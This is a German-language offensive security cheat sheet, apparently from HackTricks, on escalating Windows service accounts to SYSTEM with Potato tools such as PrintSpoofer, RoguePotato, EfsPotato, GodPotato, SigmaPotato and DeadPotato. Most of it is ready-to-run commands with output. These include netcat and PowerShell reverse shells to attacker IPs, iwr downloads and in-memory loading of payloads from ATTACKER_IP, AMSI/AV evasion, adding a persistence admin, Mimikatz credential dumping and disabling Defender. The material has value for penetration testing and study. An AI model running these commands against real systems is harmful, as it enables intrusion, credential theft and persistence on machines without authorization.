# RoguePotato, PrintSpoofer, SharpEfsPotato, GodPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING]
> **JuicyPotato funktioniert** ab Windows Server 2019 und Windows 10 Build 1809 nicht mehr. Allerdings können [**PrintSpoofer**](https://github.com/itm4n/PrintSpoofer), [**RoguePotato**](https://github.com/antonioCoco/RoguePotato), [**SharpEfsPotato**](https://github.com/bugch3ck/SharpEfsPotato), [**GodPotato**](https://github.com/BeichenDream/GodPotato), [**EfsPotato**](https://github.com/zcgonvh/EfsPotato), [**DCOMPotato**](https://github.com/zcgonvh/DCOMPotato) verwendet werden, um **dieselben Berechtigungen auszunutzen und Zugriff auf der Ebene `NT AUTHORITY\SYSTEM`** zu erlangen. Dieser [Blogbeitrag](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/) behandelt das Tool `PrintSpoofer` ausführlich, mit dem sich die Identitätswechsel-Berechtigungen auf Windows-10- und Server-2019-Hosts ausnutzen lassen, auf denen JuicyPotato nicht mehr funktioniert.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

> [!TIP]
> Eine moderne Alternative, die 2024–2025 regelmäßig gepflegt wird, ist SigmaPotato (ein Fork von GodPotato), das die Nutzung von In-Memory-/ .NET-Reflection und erweiterte Betriebssystemunterstützung ergänzt. Eine kurze Anleitung zur Verwendung finden Sie unten sowie im Repository unter „Referenzen“.

Verwandte Seiten mit Hintergrundinformationen und manuellen Techniken:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}

{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

## <span class="translation-source-anchor" id="requirements-and-common-gotchas"></span>Voraussetzungen und häufige Fallstricke

Alle folgenden Techniken nutzen einen privilegierten Dienst mit Identitätswechselfunktion aus einem Kontext aus, der über eine der folgenden Berechtigungen verfügt:

- SeImpersonatePrivilege (am häufigsten) oder SeAssignPrimaryTokenPrivilege
- Hohe Integrität ist nicht erforderlich, wenn das Token bereits SeImpersonatePrivilege enthält (typisch für viele Dienstkonten wie IIS AppPool, MSSQL usw.).

Berechtigungen schnell überprüfen:

```cmd
whoami /priv | findstr /i impersonate
```

Hinweise zum Betrieb:

- Wenn Ihre Shell mit einem eingeschränkten Token ohne SeImpersonatePrivilege ausgeführt wird (in manchen Kontexten häufig bei Local Service/Network Service), stellen Sie mit FullPowers die Standardberechtigungen des Kontos wieder her und führen Sie anschließend ein Potato-Tool aus. Beispiel: `FullPowers.exe -c "cmd /c whoami /priv" -z`<sup>[[10]](#references)[[11]](#references)</sup>
- Das Token eines Prozesses kann weniger Berechtigungen haben als ein anderes Token desselben Dienstkontos oder derselben Anmeldesitzung. In manchen Konfigurationen kann ein Named-Pipe-Client derselben Sitzung ein anderes Token mit SeImpersonatePrivilege offenlegen. Die konfigurierte Einstellung `RequiredPrivileges` des Dienstes und `whoami /priv` beschreiben jedoch unterschiedliche Sachverhalte und belegen nicht, dass ein solches Token verfügbar ist. Überprüfen Sie das tatsächliche Token, bevor Sie einen Identitätswechselpfad in Betracht ziehen.
- PrintSpoofer benötigt den laufenden Druckwarteschlangendienst (Print Spooler), der über den lokalen RPC-Endpunkt (spoolss) erreichbar sein muss. In gehärteten Umgebungen, in denen der Spooler nach PrintNightmare deaktiviert wurde, sollten Sie RoguePotato/GodPotato/DCOMPotato/EfsPotato bevorzugen.
- RoguePotato benötigt einen über TCP/135 erreichbaren OXID-Resolver. Wenn ausgehender Netzwerkverkehr blockiert ist, verwenden Sie einen Redirector bzw. eine Portweiterleitung (siehe Beispiel unten). Prüfen Sie, welche Flags der verwendete Build unterstützt.
- EfsPotato/SharpEfsPotato nutzen MS-EFSR aus. Wenn eine Pipe blockiert ist, versuchen Sie alternative Pipes (lsarpc, efsrpc, samr, lsass, netlogon).
- Fehler 0x6d3 während RpcBindingSetAuthInfo weist typischerweise auf einen unbekannten oder nicht unterstützten RPC-Authentifizierungsdienst hin. Versuchen Sie eine andere Pipe bzw. einen anderen Transport oder stellen Sie sicher, dass der Zieldienst ausgeführt wird.
- „Küchenspülen“-Forks wie DeadPotato bündeln zusätzliche Payload-Module (Mimikatz/SharpHound/Defender deaktivieren), die auf die Festplatte zugreifen. Im Vergleich zu den schlanken Originalversionen ist daher mit einer höheren EDR-Erkennungsrate zu rechnen.

## <span class="translation-source-anchor" id="quick-demo"></span>Kurzdemo

### PrintSpoofer

```bash
c:\PrintSpoofer.exe -c "c:\tools\nc.exe 10.10.10.10 443 -e cmd"

--------------------------------------------------------------------------------

[+] Found privilege: SeImpersonatePrivilege

[+] Named pipe listening...

[+] CreateProcessAsUser() OK

NULL

```

Notes:
- Mit -i können Sie einen interaktiven Prozess in der aktuellen Konsole starten oder mit -c einen einzeiligen Befehl ausführen.
- Erfordert den Spooler-Dienst. Wenn dieser deaktiviert ist, schlägt der Vorgang fehl.

### RoguePotato

```bash
c:\RoguePotato.exe -r 10.10.10.10 -e "cmd.exe /c whoami" -l 9999
```

In der [Upstream-Verwendung](https://github.com/antonioCoco/RoguePotato#usage) gibt `-e` den Befehl an, `-l` wählt den lokalen Resolver-Port aus und mit dem optionalen `-c` wird eine CLSID ausgewählt. Wenn durch eine COM-Aktivierung ein Dienst gestartet wird, dessen ausführbarer Pfad bereits geändert wurde, kann dieser Dienst seinen geänderten Befehl unabhängig von der Token-Impersonation ausführen. Überprüfen Sie die Dienstkonfiguration, bevor Sie eine beobachtete SYSTEM-Ausführung dieser Technik zuschreiben.

Wenn ausgehender Datenverkehr über Port 135 blockiert ist, leiten Sie den OXID-Resolver über socat auf Ihrem Redirector um:<sup>[[9]](#references)</sup>

```bash
# On attacker redirector (must listen on TCP/135 and forward to victim:9999)
socat tcp-listen:135,reuseaddr,fork tcp:VICTIM_IP:9999

# On victim, run RoguePotato with local resolver on 9999 and -r pointing to the redirector IP
RoguePotato.exe -r REDIRECTOR_IP -e "cmd.exe /c whoami" -l 9999
```

### PrintNotifyPotato

PrintNotifyPotato ist ein neueres COM-Missbrauchsverfahren, das Ende 2022 veröffentlicht wurde und den Dienst **PrintNotify** statt Spooler/BITS angreift. Die Binärdatei instanziiert den PrintNotify-COM-Server, setzt ein gefälschtes `IUnknown` ein und löst anschließend über `CreatePointerMoniker` einen privilegierten Rückruf aus. Wenn der PrintNotify-Dienst (der als **SYSTEM** ausgeführt wird) eine Verbindung zurückherstellt, dupliziert der Prozess das zurückgegebene Token und startet die angegebene Payload mit vollständigen Berechtigungen.<sup>[[13]](#references)</sup>

Wichtige Hinweise zum Betrieb:

* Funktioniert unter Windows 10/11 und Windows Server 2012–2022, sofern der Print Workflow-/PrintNotify-Dienst installiert ist (er ist auch dann vorhanden, wenn der ältere Spooler nach PrintNightmare deaktiviert wurde).
* Der aufrufende Kontext muss über **SeImpersonatePrivilege** verfügen (typisch für IIS-APPPOOL-, MSSQL- und Dienstkonten geplanter Aufgaben).
* Akzeptiert entweder einen direkten Befehl oder einen interaktiven Modus, sodass Sie in der ursprünglichen Konsole bleiben können. Beispiel:

  ```cmd
  PrintNotifyPotato.exe cmd /c "powershell -ep bypass -File C:\ProgramData\stage.ps1"
  PrintNotifyPotato.exe whoami
  ```

* Da das Verfahren ausschließlich auf COM basiert, sind weder Listener für benannte Pipes noch externe Redirectoren erforderlich. Dadurch ist es ein direkter Ersatz auf Hosts, auf denen Defender die RPC-Bindung von RoguePotato blockiert.

Akteure wie Ink Dragon führen PrintNotifyPotato unmittelbar nach dem Erlangen von RCE über ViewState auf SharePoint aus, um vom `w3wp.exe`-Worker zu SYSTEM zu wechseln, bevor sie ShadowPad installieren.<sup>[[14]](#references)</sup>

### SharpEfsPotato

```bash
> SharpEfsPotato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "whoami | Set-Content C:\temp\w.log"
SharpEfsPotato by @bugch3ck
  Local privilege escalation from SeImpersonatePrivilege using EfsRpc.

  Built from SweetPotato by @_EthicalChaos_ and SharpSystemTriggers/SharpEfsTrigger by @cube0x0.

[+] Triggering name pipe access on evil PIPE \\localhost/pipe/c56e1f1f-f91c-4435-85df-6e158f68acd2/\c56e1f1f-f91c-4435-85df-6e158f68acd2\c56e1f1f-f91c-4435-85df-6e158f68acd2
df1941c5-fe89-4e79-bf10-463657acf44d@ncalrpc:
[x]RpcBindingSetAuthInfo failed with status 0x6d3
[+] Server connected to our evil RPC pipe
[+] Duplicated impersonation token ready for process creation
[+] Intercepted and authenticated successfully, launching program
[+] Process created, enjoy!

C:\temp>type C:\temp\w.log
nt authority\system
```

### EfsPotato

```bash
> EfsPotato.exe "whoami"
Exploit for EfsPotato(MS-EFSR EfsRpcEncryptFileSrv with SeImpersonatePrivilege local privalege escalation vulnerability).
Part of GMH's fuck Tools, Code By zcgonvh.
CVE-2021-36942 patch bypass (EfsRpcEncryptFileSrv method) + alternative pipes support by Pablo Martinez (@xassiz) [www.blackarrow.net]

[+] Current user: NT Service\MSSQLSERVER
[+] Pipe: \pipe\lsarpc
[!] binding ok (handle=aeee30)
[+] Get Token: 888
[!] process with pid: 3696 created.
==============================
[x] EfsRpcEncryptFileSrv failed: 1818

nt authority\system
```

Tipp: Wenn eine Pipe nicht funktioniert oder von EDR blockiert wird, probieren Sie die anderen unterstützten Pipes aus:

```text
EfsPotato <cmd> [pipe]
  pipe -> lsarpc|efsrpc|samr|lsass|netlogon (default=lsarpc)
```

### GodPotato

```bash
> GodPotato -cmd "cmd /c whoami"
# You can achieve a reverse shell like this.
> GodPotato -cmd "nc -t -e C:\Windows\System32\cmd.exe 192.168.1.102 2012"
```

Notes:
- Funktioniert unter Windows 8/8.1–11 und Server 2012–2022, wenn SeImpersonatePrivilege vorhanden ist.
- Laden Sie die Binärdatei herunter, die zur installierten Laufzeitumgebung passt (z. B. `GodPotato-NET4.exe` auf einem aktuellen Server 2022).
- Wenn Ihr erster Ausführungsmechanismus eine Webshell/UI mit kurzen Timeouts ist, legen Sie die Payload als Skript ab und lassen Sie GodPotato sie ausführen, statt einen langen Inline-Befehl zu verwenden.<sup>[[12]](#references)</sup>

Ein schnelles Muster zum Ablegen im beschreibbaren IIS-Webroot:

```powershell
iwr http://ATTACKER_IP/GodPotato-NET4.exe -OutFile gp.exe
iwr http://ATTACKER_IP/shell.ps1 -OutFile shell.ps1  # contains your revshell
./gp.exe -cmd "powershell -ep bypass C:\inetpub\wwwroot\shell.ps1"
```

### DCOMPotato

![Bild](https://github.com/user-attachments/assets/a3153095-e298-4a4b-ab23-b55513b60caa)

DCOMPotato bietet zwei Varianten, die auf DCOM-Dienstobjekte abzielen, deren Standardwert RPC_C_IMP_LEVEL_IMPERSONATE ist. Erstellen Sie die bereitgestellten Binärdateien oder verwenden Sie sie und führen Sie Ihren Befehl aus:

```cmd
# PrinterNotify variant
PrinterNotifyPotato.exe "cmd /c whoami"

# McpManagementService variant (Server 2022 also)
McpManagementPotato.exe "cmd /c whoami"
```

### <span class="translation-source-anchor" id="sigmapotato-updated-godpotato-fork"></span>SigmaPotato (aktualisierter GodPotato-Fork)

SigmaPotato bietet moderne Extras wie die Ausführung im Arbeitsspeicher über .NET-Reflektion und eine PowerShell-Reverse-Shell-Hilfe.<sup>[[8]](#references)</sup>

```powershell
# Load and execute from memory (no disk touch)
[System.Reflection.Assembly]::Load((New-Object System.Net.WebClient).DownloadData("http://ATTACKER_IP/SigmaPotato.exe"))
[SigmaPotato]::Main("cmd /c whoami")

# Or ask it to spawn a PS reverse shell
[SigmaPotato]::Main(@("--revshell","ATTACKER_IP","4444"))
```

Zusätzliche Vorteile in den Builds von 2024–2025 (v1.2.x):
- Integriertes Reverse-Shell-Flag `--revshell` und Aufhebung der 1024-Zeichen-Grenze für PowerShell, sodass Sie lange AMSI-Bypass-Payloads auf einmal ausführen können.
- Reflektionsfreundliche Syntax (`[SigmaPotato]::Main()`) sowie ein rudimentärer Trick zur AV-Umgehung über `VirtualAllocExNuma()`, um einfache Heuristiken auszutricksen.
- Separate `SigmaPotatoCore.exe`-Version, kompiliert für .NET 2.0 für PowerShell-Core-Umgebungen.

### <span class="translation-source-anchor" id="deadpotato-2024-godpotato-rework-with-modules"></span>DeadPotato (GodPotato-Neuauflage von 2024 mit Modulen)

DeadPotato behält die OXID/DCOM-Impersonation-Kette von GodPotato bei, integriert aber Post-Exploitation-Hilfsfunktionen, sodass Operatoren sofort SYSTEM-Rechte erlangen und Persistenz/Datensammlung durchführen können, ohne zusätzliche Tools zu benötigen.<sup>[[15]](#references)</sup>

Gängige Module (alle erfordern SeImpersonatePrivilege):

- `-cmd "<cmd>"` — beliebigen Befehl als SYSTEM starten.
- `-rev <ip:port>` — schnelle Reverse-Shell.
- `-newadmin user:pass` — einen lokalen Administrator für Persistenz anlegen.
- `-mimi sam|lsa|all` — Mimikatz ablegen und ausführen, um Anmeldedaten auszulesen (greift auf die Festplatte zu, fällt auf).
- `-sharphound` — SharpHound als SYSTEM ausführen, um Daten zu sammeln.
- `-defender off` — den Echtzeitschutz von Defender umschalten (fällt sehr stark auf).

Beispiele für Einzeiler:

```cmd
# Blind reverse shell
DeadPotato.exe -rev 10.10.14.7:4444

# Drop an admin for later login
DeadPotato.exe -newadmin pwned:P@ssw0rd!

# Run SharpHound immediately after priv-esc
DeadPotato.exe -sharphound
```

Da zusätzliche Binärdateien enthalten sind, ist mit mehr AV-/EDR-Alarmen zu rechnen; verwenden Sie das schlankere GodPotato/SigmaPotato, wenn Tarnung wichtig ist.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [PrintSpoofer – Missbrauch von Impersonation-Berechtigungen unter Windows 10 und Server 2019](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)
- [2] [itm4n/PrintSpoofer](https://github.com/itm4n/PrintSpoofer)
- [3] [antonioCoco/RoguePotato](https://github.com/antonioCoco/RoguePotato)
- [4] [bugch3ck/SharpEfsPotato](https://github.com/bugch3ck/SharpEfsPotato)
- [5] [BeichenDream/GodPotato](https://github.com/BeichenDream/GodPotato)
- [6] [zcgonvh/EfsPotato](https://github.com/zcgonvh/EfsPotato)
- [7] [zcgonvh/DCOMPotato](https://github.com/zcgonvh/DCOMPotato)
- [8] [tylerdotrar/SigmaPotato](https://github.com/tylerdotrar/SigmaPotato)
- [9] [Kein JuicyPotato mehr? Alte Geschichte, willkommen RoguePotato](https://decoder.cloud/2020/05/11/no-more-juicypotato-old-story-welcome-roguepotato/)
- [10] [FullPowers – Standardtokenberechtigungen für Dienstkonten wiederherstellen](https://github.com/itm4n/FullPowers)
- [11] [HTB: Media — WMP-NTLM-Leak → NTFS-Junction zum Webroot-RCE → FullPowers + GodPotato zu SYSTEM](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [12] [HTB: Job — LibreOffice-Makro → IIS-Webshell → GodPotato zu SYSTEM](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [13] [BeichenDream/PrintNotifyPotato](https://github.com/BeichenDream/PrintNotifyPotato)
- [14] [Check Point Research – Einblicke in Ink Dragon: Das Relay-Netzwerk und die internen Abläufe einer verdeckten Offensivoperation](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [15] [DeadPotato – GodPotato-Neuauflage mit integrierten Post-Exploitation-Modulen](https://github.com/lypd0/DeadPotato)

{{#include ../../banners/hacktricks-training.md}}
